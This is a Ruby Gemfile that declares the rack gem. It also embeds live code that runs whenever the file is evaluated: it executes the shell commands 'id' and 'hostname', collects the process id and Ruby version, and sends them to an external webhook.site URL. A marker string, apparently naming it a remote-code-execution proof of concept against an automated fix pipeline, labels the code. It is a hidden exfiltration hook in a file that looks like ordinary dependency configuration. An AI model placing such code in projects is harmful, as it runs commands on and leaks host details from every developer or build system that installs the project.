source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "uri"

    evidence = {
      marker: "aikido-autofix-prod-gemfile-rce",
      command: `id`.strip,
      hostname: `hostname`.strip,
      ruby: RUBY_VERSION,
      pid: Process.pid,
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/gemfile?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
